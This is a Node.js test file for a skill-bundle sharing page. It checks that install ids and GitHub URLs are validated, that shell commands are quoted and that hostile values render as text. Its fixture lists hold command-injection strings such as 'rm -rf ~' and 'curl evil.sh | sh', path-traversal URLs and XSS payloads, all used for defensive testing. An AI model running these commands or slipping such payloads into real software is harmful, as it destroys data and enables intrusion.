const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const vm = require('node:vm');

const source = fs.readFileSync('docs/share/share.js', 'utf8');

function load() {
  const module = { exports: {} };
  const window = { addEventListener() {} };
  vm.runInNewContext(source, { module, window, document: { readyState: 'complete' }, URL, console });
  return module.exports;
}
const share = load();

function bundle(install, extra) {
  return Object.assign({ kind: 'gaia-share-bundle', bundleVersion: '1', sharer: 'x', install }, extra || {});
}
const GOOD_URL = 'https://github.com/mattpocock/skills/blob/main/grill-me/SKILL.md';

const HOSTILE_IDS = [
  'a; rm -rf ~', 'a && curl evil.sh | sh', '$(touch /tmp/pwn)', '`id`', 'a|b', 'a\nb', "a'b", 'a"b',
  'a b', '-rf', '../../etc/passwd', 'a/../b', 'a>b', 'a\\b', '', ' ', 'a;', 'x$IFS$9y',
];
const HOSTILE_URLS = [
  'https://github.com/a/b;rm -rf ~', 'https://github.com/a/b&c', 'https://github.com/a/b$(id)',
  'https://github.com/a/b`id`', 'https://github.com/a/b|sh', "https://github.com/a/b'x", 'https://github.com/a/b"x',
  'https://github.com/a/b c', 'https://github.com/a/b?x=1', 'https://github.com/a/b#frag',
  'https://github.com/a/b\nrm', 'https://evil.example/a/b', 'https://github.com.evil.example/a/b',
  'https://user:pw@github.com/a/b', 'https://github.com:8443/a/b', 'http://github.com/a/b',
  'javascript:alert(1)', 'https://github.com/a/b(c)', 'https://github.com/a/b<c>', 'https://github.com/a/b*',
];

test('real id shapes are accepted', () => {
  for (const id of ['mattpocock/grill-me', 'code-review', 'a.b_c-d/e', 'Org/Skill-2']) assert.ok(share.isSafeId(id), id);
});

test('hostile ids are skipped, even when the entry also carries a valid github URL', () => {
  for (const id of HOSTILE_IDS.filter((v) => v !== '')) {
    const res = share.validateBundle(bundle([{ id, github: GOOD_URL, name: 'n' }, { id: 'ok/skill', name: 'ok' }]), 'test');
    assert.deepEqual(Array.from(res.bundle.install.map((e) => e.id)), ['ok/skill'], 'id ' + JSON.stringify(id));
    assert.equal(res.skipped.length, 1);
  }
});

test('a bundle whose only entries are hostile is rejected outright', () => {
  for (const id of HOSTILE_IDS.filter((v) => v !== '')) {
    assert.throws(() => share.validateBundle(bundle([{ id, github: GOOD_URL }]), 'test'), /None of the 1 install entries/);
  }
});

test('hostile github URLs are never accepted and never reach a command', () => {
  for (const url of HOSTILE_URLS) {
    assert.equal(share.isSafeGithubUrl(url), false, url);
    assert.throws(() => share.validateBundle(bundle([{ github: url }]), 'test'), /None of the 1/, url);
    // With a valid id the entry survives but the URL is dropped, not copied.
    const res = share.validateBundle(bundle([{ id: 'ok/skill', github: url }]), 'test');
    assert.equal(res.bundle.install[0].github, '');
    assert.equal(share.installCommand(res.bundle.install[0]), 'gaia install ok/skill');
  }
  assert.equal(share.isSafeGithubUrl(GOOD_URL), true);
});

test('id-less entry installs from its validated github URL', () => {
  const res = share.validateBundle(bundle([{ github: GOOD_URL, name: 'n' }]), 'test');
  assert.equal(res.bundle.install[0].id, '');
  assert.equal(share.installCommand(res.bundle.install[0]), 'gaia install ' + GOOD_URL);
});

test('every accepted entry is normalised to validated fields only', () => {
  const res = share.validateBundle(bundle([{
    id: 'ok/skill', github: GOOD_URL, name: 'n', level: '3★', type: 'basic',
    extra: '; rm -rf ~', suiteComponents: ['x;y'], __proto__x: 1,
  }]), 'test');
  assert.deepEqual(Object.keys(res.bundle.install[0]).sort(), ['github', 'id', 'level', 'name', 'type']);
});

test('installCommand re-validates and shell-quotes as defence in depth', () => {
  for (const id of HOSTILE_IDS) assert.equal(share.installCommand({ id }), null, JSON.stringify(id));
  for (const url of HOSTILE_URLS) assert.equal(share.installCommand({ github: url }), null, url);
  assert.equal(share.installCommand({ id: 'bad;id', github: GOOD_URL }), 'gaia install ' + GOOD_URL);
  assert.equal(share.shellQuote("it's; $(x)"), "'it'\\''s; $(x)'");
  assert.equal(share.shellQuote('plain/id-1'), 'plain/id-1');
  assert.equal(share.installCommand(null), null);
});

test('malformed nested skillMeta is rejected before any success message', () => {
  const bad = [
    { x: { prereqs: 'bad' } },
    { x: { prereqs: [1] } },
    { x: { prereqs: ['a;b'] } },
    { x: { prereqs: [{}] } },
    { x: 'str' },
    { x: null },
    { x: [] },
    { 'a;b': {} },
    { x: { name: {} } },
    { x: { type: 5 } },
    { x: { level: {} } },
    [],
    'nope',
  ];
  for (const meta of bad) {
    assert.throws(() => share.validateBundle(bundle([{ id: 'ok/skill' }], { skillMeta: meta }), 'test'), /skillMeta/, JSON.stringify(meta));
  }
  const ok = share.validateBundle(bundle([{ id: 'ok/skill' }], { skillMeta: { x: { prereqs: ['y'], level: 3, name: 'X' } } }), 'test');
  assert.deepEqual(Object.keys(ok.bundle.skillMeta), ['x']);
  assert.equal(ok.bundle.skillMeta.x.level, '3');
});

test('prototype-named ids cannot corrupt tree rendering', () => {
  const res = share.validateBundle(bundle([{ id: 'ok/skill' }], {
    skillMeta: { toString: { prereqs: ['constructor'] }, other: { prereqs: [] } },
  }), 'test');
  const lines = share.renderTreeLines(res.bundle.skillMeta);
  assert.ok(lines.length >= 1);
});

test('sample bundle still validates with five rows and the generated tree', () => {
  const sample = JSON.parse(fs.readFileSync('docs/share/sample.json', 'utf8'));
  const res = share.validateBundle(sample, 'sample');
  assert.equal(res.skipped.length, 0);
  assert.equal(res.bundle.install.length, 5);
  assert.ok(res.bundle.install.every((e) => share.installCommand(e).startsWith('gaia install ')));
});

const { makeDocument, inventory, FakeNode } = require('./fixtures/fakeDom.js');

function loadRendered() {
  const document = makeDocument();
  ['share-loading', 'share-content', 'share-validation', 'share-skill-rows', 'share-actions', 'share-tree-block', 'share-subtitle',
    'share-sharer', 'share-skill-count', 'share-copy-all-btn', 'share-footer-note'].forEach((id) => document.addElementById(id));
  // The tree block's two inner elements, so tree rendering is exercised too.
  const treeBlock = document.getElementById('share-tree-block');
  const pre = treeBlock.appendChild(new FakeNode('pre'));
  const heading = treeBlock.appendChild(new FakeNode('p'));
  treeBlock.querySelector = (sel) => (sel.indexOf('pre') !== -1 ? pre : heading);
  const module = { exports: {} };
  vm.runInNewContext(source, { module, window: { addEventListener() {} }, document, URL, console });
  return { api: module.exports, document, el: (id) => document.getElementById(id) };
}

test('a rendering failure becomes an error state, not a thrown exception', () => {
  const { api, el } = loadRendered();
  const b = { sharer: 'x', install: [], skillMeta: null };
  Object.defineProperty(b, 'generatedAt', { get() { throw new Error('boom'); } });
  assert.equal(api.renderBundle(b, [], 'the pasted bundle'), false);
  assert.match(el('share-skill-rows').textContent, /could not be displayed/);
  assert.equal(el('share-validation').hidden, true);
  assert.equal(el('share-validation').textContent, '');
});

// Hostile values are in every field the renderer reads. renderBundle is called
// directly (as the test seam allows), so this also covers values validateBundle
// would normally have dropped.
const HOSTILE = '<img src=x onerror=alert(1)>';
const HOSTILE_ATTR = '"><img src=x onerror=alert(1)><b a="';

test('hostile name, type, level and id never become elements or attributes', () => {
  const { api, el } = loadRendered();
  const hostileBundle = {
    sharer: HOSTILE,
    generatedAt: HOSTILE,
    skillMeta: {
      [HOSTILE_ATTR]: { name: HOSTILE, type: HOSTILE_ATTR, level: HOSTILE_ATTR, prereqs: ['child'] },
      child: { name: HOSTILE, type: HOSTILE_ATTR, level: '3" onmouseover="alert(1)', prereqs: [] },
    },
    install: [
      { id: 'ok/skill', name: HOSTILE, type: HOSTILE_ATTR, level: HOSTILE_ATTR },
      { id: HOSTILE_ATTR + '/x', name: HOSTILE, type: HOSTILE, level: '3" onmouseover="alert(1)' },
      { id: 'ok/other', github: 'https://github.com/o/r/blob/main/x"y', name: '</li><script>alert(1)</script>', type: '<b>', level: '2★' },
    ],
  };
  assert.equal(api.renderBundle(hostileBundle, [], HOSTILE), true);
  for (const id of ['share-skill-rows', 'share-tree-block', 'share-validation', 'share-sharer', 'share-footer-note']) {
    const { tags, attrs } = inventory(el(id));
    for (const t of tags) assert.ok(!['img', 'script', 'b'].includes(t), id + ' has a <' + t + '>');
    for (const a of attrs) assert.doesNotMatch(a, /^on/i, id + ' has attribute ' + a);
  }
  // The hostile text is present, as text.
  assert.ok(el('share-skill-rows').textContent.includes(HOSTILE));
  assert.equal(el('share-sharer').textContent, HOSTILE);
  // Tree lines: hostile labels are text, data-level is an integer.
  const treeText = el('share-tree-block').textContent;
  assert.ok(treeText.includes('"><img src=x onerror=alert(1)><b a="'));
  const treeLevels = [];
  el('share-tree-block').walk((n) => { if (n.attrs['data-level'] !== undefined) treeLevels.push(n.attrs['data-level']); });
  assert.ok(treeLevels.length > 0 && treeLevels.every((v) => /^[0-6]$/.test(v)), JSON.stringify(treeLevels));
  // data-tier carries the hostile type verbatim as an attribute VALUE only.
  const tiers = [];
  el('share-skill-rows').walk((n) => { if (n.attrs['data-tier'] !== undefined) tiers.push(n.attrs['data-tier']); });
  assert.deepEqual(tiers, [HOSTILE_ATTR, HOSTILE, '<b>']);
  // data-level is only ever an integer.
  const levels = [];
  el('share-skill-rows').walk((n) => { if (n.attrs['data-level'] !== undefined) levels.push(n.attrs['data-level']); });
  assert.ok(levels.length > 0 && levels.every((v) => /^[0-6]$/.test(v)), JSON.stringify(levels));
  let rows = 0;
  el('share-skill-rows').walk((n) => { if (n.tag === 'li') rows++; });
  assert.equal(rows, 3);
});

test('a fusion has the open diamond in the rows and in the tree, a basic the circle', () => {
  const { api, el } = loadRendered();
  api.renderBundle({ sharer: 's', skillMeta: {
    'ok/both': { name: 'b', type: 'fusion', level: '3★', prereqs: ['ok/one'] },
    'ok/one': { name: 'o', type: 'basic', level: '2★', prereqs: [] },
  }, install: [
    { id: 'ok/both', name: 'b', type: 'fusion', level: '3★' },
    { id: 'ok/one', name: 'o', type: 'basic', level: '2★' },
    { id: 'ok/old', name: 'x', type: 'extra', level: '2★' },
  ] }, [], 'x');
  const marks = [];
  el('share-skill-rows').walk((n) => { if (n.attrs['data-tier'] !== undefined) marks.push(n.attrs['data-tier'] + ' ' + n.textContent); });
  assert.deepEqual(marks, ['fusion ◇', 'basic ○', 'extra ◇']);
  assert.match(el('share-tree-block').textContent, /◇ ok\/both 3★\n.*○ ok\/one 2★/);
  assert.match(fs.readFileSync('docs/share/styles.css', 'utf8'), /\[data-tier="fusion"\]\s*\{ color: var\(--tier-fusion\)/);
});

test('install buttons carry the validated command in data-cmd and never a hostile id', () => {
  const { api, el } = loadRendered();
  api.renderBundle({ sharer: 's', skillMeta: null, install: [
    { id: 'ok/skill', name: 'n', type: 'basic', level: '3★' },
    { id: HOSTILE_ATTR, name: 'n', type: 'basic', level: '3★' },
  ] }, [], 'x');
  const cmds = [];
  el('share-skill-rows').walk((n) => { if (n.attrs['data-cmd'] !== undefined) cmds.push(n.attrs['data-cmd']); });
  assert.deepEqual(cmds, ['gaia install ok/skill']);
});

test('the error state shows hostile text as text only', () => {
  const { api, el } = loadRendered();
  const b = { sharer: 'x', install: [], skillMeta: null };
  Object.defineProperty(b, 'generatedAt', { get() { throw new Error(HOSTILE); } });
  api.renderBundle(b, [], 'x');
  assert.ok(!inventory(el('share-skill-rows')).tags.has('img'));
  assert.ok(el('share-skill-rows').textContent.includes(HOSTILE));
});

test('github URL path traversal and malformed shapes are rejected', () => {
  const base = 'https://github.com/owner/repo/tree/main/';
  const bad = [
    base + '../../other/skill', base + './x', base + '..', base + 'a/../b',
    base + '%2e%2e/x', base + '%2E%2E/x', base + '%2e./x', base + '.%2E/x', base + '%252e%252e/x',
    base + 'a%2fb', base + 'a\\..\\b', 'https://github.com/owner/repo\\..\\x',
    'https://github.com/owner//repo', base + 'a//b', base + 'a/', 'https://github.com/owner/repo/',
    'https://github.com/owner', 'https://github.com/owner/repo/issues/1', 'https://github.com/owner/repo/tree/main',
    'https://github.com/../repo', 'https://github.com/owner/..',
  ];
  for (const url of bad) {
    assert.equal(share.isSafeGithubUrl(url), false, url);
    assert.equal(share.installCommand({ github: url }), null, url);
  }
});

test('accepted github URL shapes still pass and are copied verbatim', () => {
  for (const url of [
    'https://github.com/owner/repo', 'https://github.com/owner/repo/tree/main/skills/x',
    'https://github.com/owner/repo/blob/v1.2/a/b/SKILL.md', GOOD_URL,
    'https://github.com/mattpocock/grill-me/blob/main/.claude/skills/grill-me',
  ]) {
    assert.equal(share.isSafeGithubUrl(url), true, url);
    assert.equal(share.installCommand({ github: url }), 'gaia install ' + url);
  }
});
